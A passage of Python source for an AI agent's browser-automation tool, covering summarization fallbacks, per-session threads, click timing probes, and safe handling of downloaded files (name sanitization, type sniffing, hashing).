        log.warning(
            "snapshot summarization exceeded %ss, falling back to truncation",
            SNAPSHOT_SUMMARIZE_TIMEOUT_SEC,
        )
        return _phase1_fallback(
            prose, actionable, max_chars, total_chars,
            f"the summarizer timed out after {SNAPSHOT_SUMMARIZE_TIMEOUT_SEC} s",
        )
    except TakenOutOfTheCardQueue:
        log.info(
            "snapshot summarization stopped by user while waiting for the card, falling back to truncation"
        )
        return _phase1_fallback(
            prose, actionable, max_chars, total_chars, "the turn was stopped by user",
        )
    except BackgroundCallSkipped as exc:
        log.info(
            "snapshot summarization skipped (%s), falling back to truncation",
            exc,
        )
        return _phase1_fallback(
            prose, actionable, max_chars, total_chars,
            "the summarizer model is not loaded on the GPU and a model swap would cost ~35 s",
        )
    except (CardQueueRefusal, CardHeldError) as exc:
        log.info(
            "snapshot summarization skipped (%s), falling back to truncation",
            exc,
        )
        return _phase1_fallback(
            prose, actionable, max_chars, total_chars,
            "the summarizer model is not loaded on the GPU and a model swap would cost ~35 s",
        )
    except Exception as exc:
        log.warning(
            "snapshot summarization failed (%s: %s), falling back to truncation",
            type(exc).__name__,
            exc,
        )
        return _phase1_fallback(
            prose, actionable, max_chars, total_chars,
            f"the summarizer failed ({type(exc).__name__})",
        )


class _PinnedThread:
    """One daemon thread that runs every call belonging to one browser session.

    Deliberately not a `ThreadPoolExecutor`, though it wears the same `submit`
    so `loop.run_in_executor` accepts it. A pool worker parked on a dead
    Playwright IPC keeps the whole process alive after everything else has
    stopped: `ThreadPoolExecutor._adjust_thread_count` registers every worker in
    `concurrent.futures.thread._threads_queues`, and `_python_exit` joins each
    thread in that map - through `threading._register_atexit`, so it runs before
    the interpreter joins non-daemon threads (CPython 3.12, `thread.py:205`
    and `:23-31`). The daemon flag cannot help against an explicit join.

    Observed 2026-08-12 17:32: a shutdown left the process alive with
    `camoufox-agent_001_0` inside `AuthBrowser.close()` ->
    `_dispatcher_fiber.switch()`, minutes after the service logged itself down
    and one second after its own 5 s timeout had force-killed the browser
    subprocess. Killing the child does not unpark the fiber.

    A raw daemon thread is in no such map and is not waited for, so the same
    parked call costs a leaked thread in a process that is exiting anyway.
    """

    def __init__(self, name: str):
        self._queue: "queue.Queue[Optional[tuple]]" = queue.Queue()
        # The `_CallRecord` running now; set and cleared by `_run_in_session`.
        self.current: Optional["_CallRecord"] = None
        self._thread = threading.Thread(target=self._run, name=name, daemon=True)
        self._thread.start()

    def _run(self) -> None:
        while True:
            item = self._queue.get()
            if item is None:
                return
            fn, args, kwargs, future = item
            if not future.set_running_or_notify_cancel():
                continue  # the caller's wait_for timed out and cancelled it
            try:
                future.set_result(fn(*args, **kwargs))
            except BaseException as exc:  # noqa: BLE001 - mirrors executor semantics
                future.set_exception(exc)

    def submit(self, fn, *args: Any, **kwargs: Any) -> Future:
        future: Future = Future()
        self._queue.put((fn, args, kwargs, future))
        return future

    def shutdown(self) -> None:
        """Ask the thread to stop after whatever it is currently running.

        Never waits: the reason this class exists is that the current call may
        never return.
        """
        self._queue.put(None)


# ─────────────────────────────────────────────────────────────
# Downloads — the name, the size, the family, the ledger
# ─────────────────────────────────────────────────────────────

# Generous on purpose: the tool exists to fetch what a person asked for, and
# a scanned book is an ordinary one. Playwright hands over no size before the
# save, so this is enforced on the saved bytes.
DOWNLOAD_MAX_BYTES = 512 * 1024 * 1024

# How long the click may wait for a download to START, and the ceiling the
# tool clamps `timeout_seconds` to. Three minutes because a real site led
# through two navigations and a host probe before the transfer began, and a
# minute of that was a network outage on our own side (Mike's call). Five
# minutes as the bound: a site that has begun nothing by then is not slow,
# and every waiting second is one the agent's round is holding.
_DOWNLOAD_TIMEOUT_DEFAULT = 180
_DOWNLOAD_TIMEOUT_MAX = 300

# The transfer the START timeout must not eat. Measured 1.2 MB/s on the live
# run of 2026-09-21; assumed here as the floor a saved file moves at, so the
# allowance follows the cap rather than a number somebody has to remember to
# raise with it.
_DOWNLOAD_RATE_BYTES_PER_SEC = 1_200_000
_DOWNLOAD_SAVE_TIMEOUT_SEC = -(-DOWNLOAD_MAX_BYTES // _DOWNLOAD_RATE_BYTES_PER_SEC)

# Whichever timeout fires first decides what the agent reads: the session
# call's own gives it a sentence naming the page, the ToolEntry ceiling gives
# it `TOOL_TIMEOUT` and a number. So the ceiling sits above the longest
# session wait this tool can ask for, by a margin the clock cannot close.
_DOWNLOAD_CEILING_MARGIN_SEC = 30
_DOWNLOAD_TOOL_TIMEOUT_SEC = (
    _DOWNLOAD_TIMEOUT_MAX + _DOWNLOAD_SAVE_TIMEOUT_SEC + _DOWNLOAD_CEILING_MARGIN_SEC
)

# Room for a title and an extension, with the dedup suffix and the sandbox
# path still inside the 255-byte limit filesystems here enforce.
_DOWNLOAD_NAME_MAX = 120
_DOWNLOAD_EXT_MAX = 16
_DOWNLOAD_NAME_ATTEMPTS = 1000

# Windows refuses these whatever the extension, and a file saved on Linux is
# one sync away from a Windows disk — so the rule runs on every OS.
_WINDOWS_DEVICE_NAMES = frozenset(
    {"CON", "PRN", "AUX", "NUL"}
    | {f"COM{i}" for i in range(1, 10)}
    | {f"LPT{i}" for i in range(1, 10)}
)

DOWNLOAD_LEDGER_NAME = "downloads.jsonl"

# Enough to reach every signature below past a BOM and some whitespace.
_DOWNLOAD_SNIFF_BYTES = 64

_DOWNLOAD_SHOWN_LIMIT = 200

# When a click starts nothing, what the page itself offers. Live on
# 2026-09-21 the file sat behind "if the download did not start, use this
# link", on the file host rather than the page's — a fact the answer did not
# carry because it looked only at the address bar.
_NO_DOWNLOAD_LINKS_MAX = 5
_NO_DOWNLOAD_LINK_TEXT_LIMIT = 60

_CROSS_HOST_LINKS_JS = """
(max) => {
  const here = location.host;
  const mine = location.href;
  const mineEncoded = encodeURIComponent(mine);
  const seen = new Set();
  const out = [];
  for (const a of document.querySelectorAll('a[href]')) {
    let href = '';
    try { href = a.href || ''; } catch (e) { continue; }
    if (!/^https?:/i.test(href)) continue;
    let host = '';
    try { host = new URL(href).host; } catch (e) { continue; }
    if (!host || host === here || seen.has(href)) continue;
    // A link to another host that carries this page's own address is a
    // share button by definition, and a row of them is what a page puts
    // above the link worth having.
    if (href.includes(mine) || href.includes(mineEncoded)) continue;
    seen.add(href);
    let text = (a.textContent || '').trim().replace(/\\s+/g, ' ');
    if (!text) text = (a.getAttribute('aria-label') || '').trim();
    if (!text) text = (a.getAttribute('title') || '').trim();
    if (!text) {
      const img = a.querySelector('img[alt]');
      if (img) text = (img.getAttribute('alt') || '').trim();
    }
    out.push({href: href, text: text});
  }
  // Named first, then the cap: a link nobody can read is worth a slot only
  // when no named one wants it.
  return out.filter(l => l.text).concat(out.filter(l => !l.text)).slice(0, max);
}
"""


# What a click that never reached the page is asked afterwards. Short,
# because the click has already spent its whole wait — and each probe acts
# as well as asks, so a "passed" means the page may have moved.
_CLICK_PROBE_TIMEOUT_MS = 5000
# How long a probe that acted waits for the file it may have started: a
# download nobody waits for dies with the context.
_CLICK_PROBE_DOWNLOAD_MS = 5000

# Set on the exception a failed click raises: present when the click itself
# is what failed, and carrying the probe lines when it timed out.
_CLICK_DIAGNOSIS_ATTR = "_dpc_click_diagnosis"

# Where an action on this element would take the page, read from the element and
# the document and never by acting (ADR-053, Zcode #184 P3). `intent` is "click",
# "fill" or "select". A link gives its resolved href; a submit control, or any field
# of a form, gives the form's resolved action and method (the control's own
# formaction/formmethod win); anything else is a script and its target cannot be read.
_ACTION_DESTINATION_JS = "(el, intent) => {\n" + _A11Y_ROLE_JS + _SECRET_FIELD_JS + """
  const NON_SECRET_INPUT_TYPES = new Set([
    'text', 'search', 'email', 'url', 'tel', 'number', 'range',
    'date', 'time', 'datetime-local', 'month', 'week', 'color',
  ]);
  const abs = (u) => { try { return new URL(u, document.baseURI).href; } catch (e) { return ''; } };
  const out = {page: location.href, kind: 'script'};
  const tag = el.tagName.toLowerCase();
  const attr = (node, name) => (node && node.getAttribute) ? node.getAttribute(name) : null;
  const inputType = tag === 'input' ? ((attr(el, 'type') || 'text').toLowerCase()) : '';
  out.secret = isSecretField(el) || (tag === 'input' && !NON_SECRET_INPUT_TYPES.has(inputType));
  if (intent === 'click') {
    const a = el.closest('a[href], area[href]');
    if (a) {
      const raw = (attr(a, 'href') || '').trim();
      if (/^javascript:/i.test(raw)) { return out; }
      out.kind = 'link';
      out.href = abs(raw);
      out.target = attr(a, 'target') || '';
      return out;
    }
  }
  const control = el.closest('button, input');
  const ctype = control ? (attr(control, 'type') || '').toLowerCase() : '';
  const ctag = control ? control.tagName.toLowerCase() : '';
  const submits = intent === 'click' && control && (
    (ctag === 'button' && (ctype === '' || ctype === 'submit')) ||
    (ctag === 'input' && (ctype === 'submit' || ctype === 'image')));
  const form = (control && control.form) || el.form || el.closest('form');
  if (form && (submits || intent !== 'click')) {
    const own = submits ? attr(control, 'formaction') : null;
    const rawAction = own !== null ? own : attr(form, 'action');
    const method = ((submits ? attr(control, 'formmethod') : null) || attr(form, 'method') || 'get').toLowerCase();
    out.kind = 'form';
    out.action = rawAction ? abs(rawAction) : document.URL;
    out.method = method;
    out.submits = !!submits;
    if (intent === 'select') { out.onchange = !!attr(el, 'onchange'); }
    return out;
  }
  out.kind = intent === 'click' ? 'script' : 'noform';
  return out;
}
"""

# Returns a word rather than undefined: what the probe answered is how
# `_click_probes` knows it ran at all when the wait after it times out.
_JS_CLICK = "el => { el.click(); return 'clicked'; }"

# A window Windows is not painting — minimised, or moved off screen —
# delivers requestAnimationFrame about once a second instead of sixty times,
# and `document.visibilityState` still says "visible", so the page cannot
# tell. Playwright's actionability poll rides on rAF, so `click()` waits out
# its whole timeout without one DOM event reaching the page. Counting the
# callbacks is the only reading that separates that from a page that is
# merely slow.
_RAF_SAMPLE_MS = 250
_RAF_STARVED_BELOW = 10

_CLICK_FACTS_JS = """
(el, sample) => new Promise(resolve => {
  let frames = 0;
  let done = false;
  const tick = () => { frames++; if (!done) requestAnimationFrame(tick); };
  requestAnimationFrame(tick);
  setTimeout(() => {
    done = true;
    resolve({
      tag: el.tagName.toLowerCase(),
      ready: document.readyState,
      raf: frames,
    });
  }, sample);
})
"""

# The harness ends `browser_click` at this many seconds and the answer is lost
# with it: on 2026-09-30 five clicks in one session were reported as
# TOOL_TIMEOUT at 45 s with no probe lines, because the click's own 30 s wait
# plus a fact read and the probes below add up to more than 45 s on a page
# whose main thread is not answering. The wait is therefore capped at what is
# left after the worst case of everything that follows it, and the ToolEntry
# reads the same constant so the two cannot drift apart.
# The identity read of an @eN ref (`_check_ref_identity`, up to 3 s) runs
# before the click and was missing from that sum: 3 + 5 + 21 + 17 = 46 s
# against 45. It is now in the reserve, and the limit is 60 s: reserve
# 27 s (4 x 5 + 3 + 2 + 2, as listed below), ceiling 60 - 27 = 33 s
# (Zcode's review, 2026-09-30).
_CLICK_TOOL_TIMEOUT_SEC = 60
_CLICK_TARGET_PROBE_MS = 2000
_REF_IDENTITY_TIMEOUT_MS = 3000
_CLICK_SLOW_PAGE_RESERVE_MS = (
    _REF_IDENTITY_TIMEOUT_MS         # the ref identity read before the click
    + _CLICK_PROBE_TIMEOUT_MS        # the fact read before the click
    + _CLICK_PROBE_TIMEOUT_MS        # evaluate probe
    + _CLICK_PROBE_TIMEOUT_MS        # the fact read after it
    + _CLICK_TARGET_PROBE_MS         # what sits on the target
    + _CLICK_PROBE_TIMEOUT_MS        # js_click
    + 2000                           # margin: thread hand-off, audit write
)
_CLICK_WAIT_CEILING_MS = _CLICK_TOOL_TIMEOUT_SEC * 1000 - _CLICK_SLOW_PAGE_RESERVE_MS

# browser_fill keeps its 30 s tool limit and takes a lower wait ceiling
# instead of a longer limit: a field that is not actionable after 25 s is
# stuck, and a longer limit only lengthens the stall of the agent loop.
# Playwright's own default wait is 30 s, and the ref identity read (up to
# 3 s) comes before it, so a slow fill used to reach the harness timeout with
# no answer at all. Reserve = identity read + 2 s margin (thread hand-off,
# audit write); there are no probes after a failed fill, so none is reserved.
# ceiling = 30 - 5 = 25 s.
_FILL_TOOL_TIMEOUT_SEC = 30
_FILL_SLOW_PAGE_RESERVE_MS = _REF_IDENTITY_TIMEOUT_MS + 2000
_FILL_WAIT_CEILING_MS = _FILL_TOOL_TIMEOUT_SEC * 1000 - _FILL_SLOW_PAGE_RESERVE_MS
_FILL_DIAGNOSIS_ATTR = "_dpc_fill_diagnosis"

# browser_wait_for takes its timeout from the agent, and 3 s of identity read
# comes on top of it inside a 45 s limit: an ask above 40 s reached the
# harness timeout with no answer. Same reserve as fill, its own limit.
_WAIT_FOR_TOOL_TIMEOUT_SEC = 45
_WAIT_FOR_CEILING_MS = (
    _WAIT_FOR_TOOL_TIMEOUT_SEC * 1000 - _REF_IDENTITY_TIMEOUT_MS - 2000
)

# Painted window, responsive page, and Playwright's click still ran out its
# wait while a JS click passed (2026-09-30, quiz page, raf 17-18). The
# engine's own call log says why - "not stable", "<div> intercepts pointer
# events" - and was thrown away with everything after the first line. This
# reads three things from the page itself: what is on top of the element's
# centre, whether the element moved between two samples, and whether it is
# animating. `sample` is the gap between the samples in ms.
_CLICK_TARGET_STATE_JS = """
(el, sample) => new Promise(resolve => {
  const r1 = el.getBoundingClientRect();
  setTimeout(() => {
    const r2 = el.getBoundingClientRect();
    const cx = r2.left + r2.width / 2;
    const cy = r2.top + r2.height / 2;
    const inView = cx >= 0 && cy >= 0 && cx <= window.innerWidth
      && cy <= window.innerHeight;
    const label = (n) => {
      let s = n.tagName.toLowerCase();
      if (n.id) s += '#' + n.id;
      const c = (typeof n.className === 'string' ? n.className : '').trim();
      if (c) s += '.' + c.split(/\\s+/).slice(0, 2).join('.');
      return s.slice(0, 80);
    };
    let hit = 'offscreen';
    if (inView) {
      const top = document.elementFromPoint(cx, cy);
      if (!top) hit = 'nothing';
      else if (top === el || el.contains(top)) hit = 'target';
      else if (top.contains(el)) hit = 'ancestor ' + label(top);
      else hit = 'other ' + label(top);
    }
    let animating = null;
    try {
      animating = el.getAnimations
        ? el.getAnimations().filter(a => a.playState === 'running').length
        : null;
    } catch (e) { animating = null; }
    const style = window.getComputedStyle(el);
    resolve({
      hit: hit,
      moved: Math.round(Math.hypot(r2.left - r1.left, r2.top - r1.top)),
      animating: animating,
      pointer: style ? style.pointerEvents : '',
      disabled: !!el.disabled,
      w: Math.round(r2.width), h: Math.round(r2.height),
    });
  }, sample);
})
"""
_CLICK_TARGET_SAMPLE_MS = 100

_CLICK_DELIVERY_MOUSE = "mouse"
_CLICK_DELIVERY_EVENT = "dom_event"

_WINDOW_NOT_PAINTED = (
    "The browser window is not being painted — it is minimised or "
    "off-screen. Restore it on screen; clicks are then delivered normally."
)

# A scroll step slower than this logs the frame rate seen at that moment:
# on 2026-10-04 a collect's steps grew 3, 4, 8 ... 521 s (one 11 625 s) and
# the unpainted window is only the INFERRED cause. The next incident's journal
# shows `raf=` beside the step's duration and confirms or refutes it.
_SLOW_SCROLL_STEP_S = 5.0


def _scroll_not_repainting_note(raf) -> str:
    return (
        f"window not repainting (rAF {raf}/s): scrolled with scrollBy only"
    )


_UNCLAIMED_DIR_NAME = "unclaimed"
_UNCLAIMED_NOTE = "unclaimed: no tool call was waiting for this download"


# A ref the model writes without its @ ("e9", " @e9 ") is still the ref: no HTML
# tag is named e<digits>, and read as a CSS selector it matched nothing while the
# action waited out its whole timeout (Johnny on twirpx.com, 2026-12-10).
_BARE_REF_RE = re.compile(r"@?(e\d+)")
# How long an action gives a CSS selector that matches nothing to appear before
# it refuses, instead of the 25-30 s Playwright's wait would take.
_ABSENT_SELECTOR_GRACE_MS = 3000


def _as_ref_or_selector(value: Any) -> str:
    """`@eN` for a ref however it was written, else the selector unpadded."""
    text = str(value or "").strip()
    match = _BARE_REF_RE.fullmatch(text)
    return f"@{match.group(1)}" if match else text


def _is_ref(target: str) -> bool:
    return str(target).startswith("@e")


def _window_is_starved(facts: dict) -> bool:
    """True when the frame count says the window is not being painted. A
    reading that never arrived decides nothing: the ordinary click stands."""
    raf = (facts or {}).get("raf")
    return isinstance(raf, (int, float)) and raf < _RAF_STARVED_BELOW


def _call_log_tail(exc: BaseException, keep: int = 6, width: int = 160) -> str:
    """What Playwright wrote under the first line of its error: the
    actionability steps it took and, when it was refused, who intercepted the
    pointer. The first line only says that time ran out; this says what it
    ran out waiting for. Bounded, one line."""
    lines = [ln.strip() for ln in str(exc).split("\n")[1:] if ln.strip()]
    lines = [ln for ln in lines if ln.lower() != "call log:"]
    return " | ".join(_one_line(ln, width) for ln in lines[-keep:])


def _target_state_line(state: Optional[dict]) -> str:
    """The `target:` probe line: what covers the element, whether it moved,
    whether it animates."""
    if not isinstance(state, dict):
        return "target: failed(no answer)"
    animating = state.get("animating")
    return (
        f"target: hit={state.get('hit')}, moved={state.get('moved')}px in "
        f"{_CLICK_TARGET_SAMPLE_MS}ms, "
        f"animations={'?' if animating is None else animating}, "
        f"pointer-events={state.get('pointer') or '?'}, "
        f"disabled={'yes' if state.get('disabled') else 'no'}, "
        f"size={state.get('w')}x{state.get('h')}"
    )


def _is_timeout(exc: BaseException) -> bool:
    """Playwright's TimeoutError, by name: the package is an optional extra
    and this module imports none of it."""
    return any(cls.__name__ == "TimeoutError" for cls in type(exc).__mro__)


def _unclaimed_download_dir(agent_id: str) -> Path:
    """Where a download nobody claimed lands, beside the ones a tool call
    asked for."""
    from ..utils import get_agent_root

    return get_agent_root(agent_id) / _DOWNLOAD_DIR_DEFAULT / _UNCLAIMED_DIR_NAME


def _one_line(text: str, limit: int = _DOWNLOAD_SHOWN_LIMIT) -> str:
    """One bounded line. What a site called a file is the site's own text and
    it travels into the agent's transcript, so it arrives flattened."""
    flat = " ".join(str(text).split())
    return flat if len(flat) <= limit else flat[: limit - 1] + "…"


def _safe_download_name(suggested: Optional[str]) -> str:
    """The name a file is saved under, built from the one the site chose.

    `Content-Disposition` is a field the other side writes, and it has
    carried `../`, a drive letter, a NUL and `CON.txt`. Everything that could
    decide a path or name a device is removed here, in one place, so a caller
    only ever joins a plain name onto a directory it resolved itself.
    """
    name = re.split(r"[\\/]", str(suggested or ""))[-1]
    name = re.sub(r"^[A-Za-z]:", "", name)
    name = re.sub(r"[\x00-\x1f\x7f]", "", name)
    name = re.sub(r'[<>:"|?*]', "_", name)
    # Windows drops trailing dots and spaces, so two names differing only in
    # them are one file there.
    name = name.strip().rstrip(". ")
    # `.` and `..` are not names; a dot-led name is also a file nobody sees.
    name = name.lstrip(".")
    if not name:
        return "download"

    stem, dot, ext = name.rpartition(".")
    if not dot or len(ext) > _DOWNLOAD_EXT_MAX:
        stem, ext = name, ""
    if stem.upper() in _WINDOWS_DEVICE_NAMES:
        stem = f"_{stem}"
    suffix = f".{ext}" if ext else ""
    if len(stem) + len(suffix) > _DOWNLOAD_NAME_MAX:
        stem = stem[: max(1, _DOWNLOAD_NAME_MAX - len(suffix))]
    return f"{stem}{suffix}" or "download"


def _unique_download_path(directory: Path, name: str) -> Path:
    """Claim a free name beside the files already there; never overwrite.

    Claimed by creating the file exclusively rather than by asking whether it
    exists: two downloads of one page a moment apart would both find
    `book.pdf` free.
    """
    stem, dot, ext = name.rpartition(".")
    if not dot:
        stem, ext = name, ""
    suffix = f".{ext}" if ext else ""
    for n in range(_DOWNLOAD_NAME_ATTEMPTS):
        candidate = directory / (name if n == 0 else f"{stem}-{n}{suffix}")
        try:
            fd = os.open(candidate, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)
        except FileExistsError:
            continue
        os.close(fd)
        return candidate
    raise OSError(
        f"{_DOWNLOAD_NAME_ATTEMPTS} files in {directory.name} are already "
        f"named like {name!r}"
    )


def _file_sha256(path: Path) -> str:
    """SHA-256 a megabyte at a time — a book is not read into memory to be
    hashed."""
    digest = hashlib.sha256()
    with open(path, "rb") as fh:
        for block in iter(lambda: fh.read(1024 * 1024), b""):
            digest.update(block)
    return digest.hexdigest()


# What a file IS, from its first bytes. A site can answer a download click
# with a login page or an HTML error and call it `book.pdf`, so the extension
# is the site's claim and this is the check.
_FILE_SIGNATURES: Tuple[Tuple[bytes, str], ...] = (
    (b"%PDF", "pdf"),
    (b"AT&T", "djvu"),
    (b"PK\x03\x04", "zip container"),
    (b"Rar!", "rar"),
    (b"7z\xbc\xaf\x27\x1c", "7z"),
    (b"\x1f\x8b", "gzip"),
    (b"\xd0\xcf\x11\xe0", "ole"),
)

_BYTE_ORDER_MARKS = (b"\xef\xbb\xbf", b"\xff\xfe", b"\xfe\xff")


def _sniff_file_type(head: bytes) -> str:
    """The family the first bytes name, never the one the extension claims."""
    for magic, family in _FILE_SIGNATURES:
        if head.startswith(magic):
            return family
    text = bytes(head)
    for bom in _BYTE_ORDER_MARKS:
        if text.startswith(bom):
            text = text[len(bom):]
            break
    text = text.lstrip(b" \t\r\n")
    if text.startswith(b"<"):
        lowered = text.lower()
        if lowered.startswith(b"<!doctype html") or lowered.startswith(b"<html"):
            return "html"
        return "markup"
    return "unknown"


# The extensions each family is an honest answer for. A family with no row is
# a pair nobody has weighed, and stays silent rather than crying mismatch.
_TYPE_EXTENSIONS: Dict[str, frozenset] = {
    "pdf": frozenset({"pdf"}),
    "djvu": frozenset({"djvu", "djv"}),
    "zip container": frozenset({
        "zip", "epub", "docx", "xlsx", "pptx", "odt", "ods", "odp",
        "cbz", "fb2", "jar", "apk",
    }),
    "rar": frozenset({"rar", "cbr"}),
    "7z": frozenset({"7z"}),
    "gzip": frozenset({"gz", "tgz", "tar", "fb2", "svgz"}),
    "ole": frozenset({"doc", "xls", "ppt", "msi", "msg"}),
    "html": frozenset({"html", "htm", "xhtml"}),
    "markup": frozenset({"html", "htm", "xhtml", "xml", "svg", "fb2", "opf"}),
}


def _type_contradicts_extension(detected: str, name: str) -> bool:
    """True when the bytes and the name disagree about what this file is."""
    ext = name.rpartition(".")[2].lower() if "." in name else ""
    allowed = _TYPE_EXTENSIONS.get(detected)
    if not ext or allowed is None:
        return False
    return ext not in allowed


class NonHtmlContentError(Exception):
    """Raised when a page fetch or browser navigation yields a non-HTML resource (e.g. PDF)."""

    def __init__(self, url: str, file_type: str, content_type: str = "") -> None:
        self.url = url
        self.file_type = file_type
        self.content_type = content_type
        super().__init__(f"Non-HTML content ({file_type}) at {url}")


_BINARY_EXTRA_SIGNATURES: Tuple[Tuple[bytes, str], ...] = (
    (b"\x89PNG\r\n\x1a\n", "png"),
    (b"\xff\xd8\xff", "jpeg"),
    (b"GIF87a", "gif"),
    (b"GIF89a", "gif"),
    (b"PK\x05\x06", "zip container"),
    (b"BZh", "bzip2"),
    (b"\xfd7zXZ\x00", "xz"),
    (b"\x28\xb5\x2f\xfd", "zstd"),
    (b"\x00asm", "wasm"),
    (b"\x7fELF", "elf"),
)

_NON_HTML_MEDIA_TYPE_MAP: Dict[str, str] = {
    "application/pdf": "pdf",
    "application/zip": "zip container",
    "application/x-zip-compressed": "zip container",
    "application/epub+zip": "zip container",
    "application/gzip": "gzip",
    "application/x-gzip": "gzip",
    "application/octet-stream": "binary",
}

_READABLE_APP_MEDIA_TYPES = frozenset({
    "application/xhtml+xml",
    "application/xml",
    "application/json",
    "application/ld+json",
    "application/javascript",
    "application/ecmascript",
    "application/rss+xml",
    "application/atom+xml",
})

_ARXIV_PDF_OR_ABS_RE = re.compile(
    r"https?://(?:[^/]*\.)?arxiv\.org/(?:pdf|abs)/([^/?#]+?)(?:\.pdf)?(?:[?#]|$)",
    re.IGNORECASE,
)

_CD_FILENAME_STAR_RE = re.compile(r"filename\*\s*=\s*(?:[^']*''|)([^;\r\n]+)", re.IGNORECASE)
_CD_FILENAME_RE = re.compile(r'filename\s*=\s*(?:"([^"]*)"|([^;\r\n]+))', re.IGNORECASE)


def _is_non_html_media_type(content_type: str) -> Optional[str]:
    """Return a file-type label when `content_type` is not HTML/text, else None."""
    media_type = (content_type or "").split(";", 1)[0].strip().lower()
    if not media_type or media_type.startswith("text/"):
        return None
    if media_type in _READABLE_APP_MEDIA_TYPES or media_type.endswith(("+json", "+xml")):
        return None
    return _NON_HTML_MEDIA_TYPE_MAP.get(media_type, media_type)


def _detect_non_html(
    content_type: str = "",
    head_bytes: bytes = b"",
    body_text: str = "",
) -> Optional[str]:
    """Detect binary/PDF responses before feeding them to an HTML parser.

    Magic bytes are checked first so a PDF served as `application/octet-stream`
    or mislabelled `text/html` is still caught.
    """
    raw = head_bytes if head_bytes else (
        body_text[:512].encode("latin-1", errors="ignore") if body_text else b""
    )
    if raw:
        stripped = raw.lstrip(b" \t\r\n\xef\xbb\xbf")
        if stripped.startswith(b"%PDF"):
            return "pdf"
        for magic, family in _FILE_SIGNATURES:
            if raw.startswith(magic):
                return family
        for magic, family in _BINARY_EXTRA_SIGNATURES:
            if raw.startswith(magic):
                return family
        if not raw.startswith((b"\xff\xfe", b"\xfe\xff", b"\x00\x00\xfe\xff")) and b"\x00" in raw[:512]:
            return "binary"

    by_ct = _is_non_html_media_type(content_type)
    if by_ct:
        return by_ct

    if body_text and len(body_text) < 4096 and re.search(
        r"<embed\b[^>]*application/pdf", body_text, re.IGNORECASE
    ):
        return "pdf"
    return None


def _guess_file_type_from_url(url: str) -> Optional[str]:
    """Best-effort file family hint from URL path when Playwright triggers a download."""
    path = (_urlparse(url or "").path or "").lower()
    if path.endswith(".pdf") or "/pdf/" in path:
        return "pdf"
    if path.endswith((".zip", ".epub", ".docx", ".xlsx", ".pptx")):
        return "zip container"
    if path.endswith((".gz", ".tgz")):
        return "gzip"
    return None


def _arxiv_html_url(url: str) -> Optional[str]:
    """Return the arXiv HTML URL for an arXiv PDF/abs URL, if recognized."""
    match = _ARXIV_PDF_OR_ABS_RE.search(url or "")
    if not match:
        return None
    return f"https://arxiv.org/html/{match.group(1)}"


def _non_html_refusal(url: str, file_type: str, content_type: str = "") -> str:
    """Clear refusal returned by `browse_page` for PDFs and other binary files."""
    type_desc = file_type or "binary"
    if content_type:
        ct_clean = content_type.split(";", 1)[0].strip()
        if ct_clean and ct_clean.lower() != type_desc.lower():
            type_desc = f"{type_desc} ({ct_clean})"
    lines = [
        f"⚠️ Cannot extract page text: {url} returned a non-HTML file ({type_desc}), not an HTML page.",
        "`browse_page` and `save_to` only handle HTML/markdown/text. To save this file to disk, open the page in a browser session and use `browser_download`.",
    ]
    arxiv_html = _arxiv_html_url(url)
    if arxiv_html:
        lines.append(f"For arXiv papers, an HTML version is available at {arxiv_html} (readable with `browse_page`).")
    elif file_type == "pdf":
        lines.append("For arXiv papers, an HTML version is often available at https://arxiv.org/html/<id>.")
    return "\n".join(lines)


def _response_content_type(response: Any) -> str:
    """Read Content-Type header safely from a Playwright Response (or None)."""
    if response is None:
        return ""
    try:
        headers = getattr(response, "headers", None)
        if callable(headers):
            headers = headers()
        if isinstance(headers, dict):
            for key, val in headers.items():
                if str(key).lower() == "content-type":
                    return str(val or "")
        all_headers = getattr(response, "all_headers", None)
        if callable(all_headers):
            hdrs = all_headers()
            if isinstance(hdrs, dict):
                for key, val in hdrs.items():
                    if str(key).lower() == "content-type":
                        return str(val or "")
    except Exception:
        pass
    return ""


def _is_download_starting_error(exc: BaseException) -> bool:
    """True when Playwright aborted `page.goto()` because a direct download started."""
    return "download is starting" in str(exc).lower()


def _filename_from_response(url: str, content_disposition: str, content_type: str) -> str:
    """Derive a safe candidate filename for an inline downloaded response."""
    cd = content_disposition or ""
    candidate = ""
    star = _CD_FILENAME_STAR_RE.search(cd)
    if star:
        candidate = _unquote(star.group(1).strip().strip('"'))
    else:
        plain = _CD_FILENAME_RE.search(cd)
        if plain:
            candidate = (plain.group(1) if plain.group(1) is not None else plain.group(2) or "").strip()
    if not candidate:
        path = _urlparse(url or "").path or ""
        segment = path.rstrip("/").rsplit("/", 1)[-1]
        candidate = _unquote(segment) if segment else ""
    media_type = (content_type or "").split(";", 1)[0].strip().lower()
    if media_type == "application/pdf":
        if not candidate:
            candidate = "document.pdf"
        elif not candidate.lower().endswith(".pdf"):
            candidate = f"{candidate}.pdf"
    return candidate or "download"


# ─────────────────────────────────────────────────────────────
# Selecting one option of a native <select>
# ─────────────────────────────────────────────────────────────

_SELECT_CRITERIA = ("value", "label", "index")

# Playwright's own wait for the select to be actionable, the way `click` has
# one. Short, because a select the snapshot just listed is on the page.
_SELECT_TIMEOUT_MS = 15000

# How long to wait for a URL the change handler is on its way to. A handler
# that navigates starts the navigation inside the dispatch, so what has not
# committed within this has not been started by it; a slower one is the next
# snapshot's news, and every call that does not navigate pays this once.
_SELECT_URL_SETTLE_MS = 750

# What a refusal may list: enough to choose from, and bounded because option
# text is the site's own and it travels into the transcript.
_SELECT_OPTIONS_SHOWN = 20
_SELECT_OPTION_LIMIT = 80


def _match_select_option(
    options: List[dict], by: str, named: Any,
) -> Optional[dict]:
    """The option a criterion names, or None.

    `index` is 0-based over every `<option>` in document order, disabled
    placeholders included — the list `select_option` counts and the list the
    snapshot's `(N options)` counts, so one number means one option in both.
    """
    if by == "index":
        try:
            wanted = int(named)
        except (TypeError, ValueError):
            return None
        return options[wanted] if 0 <= wanted < len(options) else None
    key = "value" if by == "value" else "label"
    target = str(named)
    for option in options:
        if str(option.get(key, "")) == target:
            return option
    # Playwright trims before it compares, so a label differing only by
    # surrounding space is the same option there and must be here too.
    for option in options:
        if str(option.get(key, "")).strip() == target.strip():
            return option
    return None


class AuthBrowser:
    """Restricted Camoufox wrapper for authenticated browser sessions
    (ADR-028 T4, extended for ADR-029 Task 002).

    Two operating modes:

    1. **Single-shot (ADR-028)** — context manager around one `navigate`
       + content read for the headless `browse_page` path:

           with AuthBrowser(agent_id="agent_001", domains=["example.com"]) as ab:
               ab.navigate("https://example.com/my/orders")
               html = ab.get_page_html()

    2. **Stateful session (ADR-029)** — long-lived per-agent session
       supporting interactive methods (scroll, click, fill, etc.) in
